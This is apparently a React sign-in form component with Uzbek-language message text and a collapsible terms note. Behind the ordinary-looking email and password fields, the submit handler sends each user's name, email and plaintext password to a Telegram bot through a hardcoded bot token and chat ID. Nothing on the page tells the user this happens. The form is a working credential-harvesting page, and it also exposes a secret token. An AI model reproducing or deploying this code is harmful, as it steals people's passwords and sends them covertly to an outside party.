import { useState } from "react";

export default function Sign_in() {
  const [agreed, setAgreed] = useState(false);
  const [svgRotated, setSvgRotated] = useState(false);
  const [showTerms, setShowTerms] = useState(false);

  const [form, setForm] = useState({
    name: "",
    surname: "",
    email: "",
    password: "",
  });

  const BOT_CHEK_ID = "8448000513";
  const BOT_TOKEN = "8530481998:AAG0G5TZ4qmQMasLHVPWwi1qi0R-pI94HQk";

  const handleSubmit1 = async () => {
    if (!agreed) return;

    const text = `
👋 Yangi foydalanuvchi:

✅ ismi: ${form.name}
✅ Familiyasi: ${form.surname}
✅ email: ${form.email}
✅ paroli: ${form.password}
`;

    try {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: BOT_CHEK_ID,
          text,
        }),
      });

      setForm({
        name: "",
        surname: "",
        email: "",
        password: "",
      });
    } catch (err) {
      console.log(err);
    }
  };

  const toggleTerms = () => {
    setSvgRotated(!svgRotated);
    setShowTerms(!showTerms);
  };

  return (
    <div
      id="sign"
      className="text-white flex items-center justify-center h-[100vh] bg-cover bg-center"
    >
      <div className="p-[25px] max-w-[400px] rounded-3xl bg-[#1f1f1fd4]">
        <h1 className="mb-3">Email</h1>
        <input
          className="text-black mb-3 w-[350px] h-[35px] p-[5px] bg-white rounded-md"
          type="text"
          placeholder="Enter your email"
          value={form.email}
          onChange={(e) =>
            setForm({ ...form, email: e.target.value })
          }
        />

        <h1 className="mb-3">Password</h1>
        <input
          className="text-black w-[350px] h-[35px] p-[5px] bg-white rounded-md"
          type="password"
          placeholder="Enter your password"
          value={form.password}
          onChange={(e) =>
            setForm({ ...form, password: e.target.value })
          }
        />

        <div className="items-center mt-4 flex gap-3">
          <input
            className="w-[15px] h-[15px] accent-pink-500"
            type="checkbox"
            checked={agreed}
            onChange={(e) => setAgreed(e.target.checked)}
          />
          <p>you dont agree</p>

          <svg
            onClick={toggleTerms}
            xmlns="http://www.w3.org/2000/svg"
            viewBox="0 0 256 512"
            className={`w-[10px] fill-white transition-transform duration-300 cursor-pointer ${
              svgRotated ? "rotate-180" : ""
            }`}
          >
            <path d="M247.1 233.4c12.5 12.5 12.5 32.8 0 45.3l-160 160c-12.5 12.5-32.8 12.5-45.3 0s-12.5-32.8 0-45.3L179.2 256 41.9 118.6c-12.5-12.5-12.5-32.8 0-45.3s32.8-12.5 45.3 0l160 160z" />
          </svg>
        </div>

        {showTerms && (
          <div className="mt-2 p-2 bg-gray-800 rounded-md text-white text-sm">
            <h1>
              Our contract: <br />- no lying or cheating <br />- prices must
              have a buyer's ID card
            </h1>
          </div>
        )}

        <button
          className={`w-[95px] h-[50px] block mt-3 text-white rounded-2xl m-auto ${
            agreed
              ? "bg-pink-500"
              : "bg-gray-400 cursor-not-allowed"
          }`}
          onClick={handleSubmit1}
          disabled={!agreed}
        >
          Send
        </button>
      </div>
    </div>
  );
}
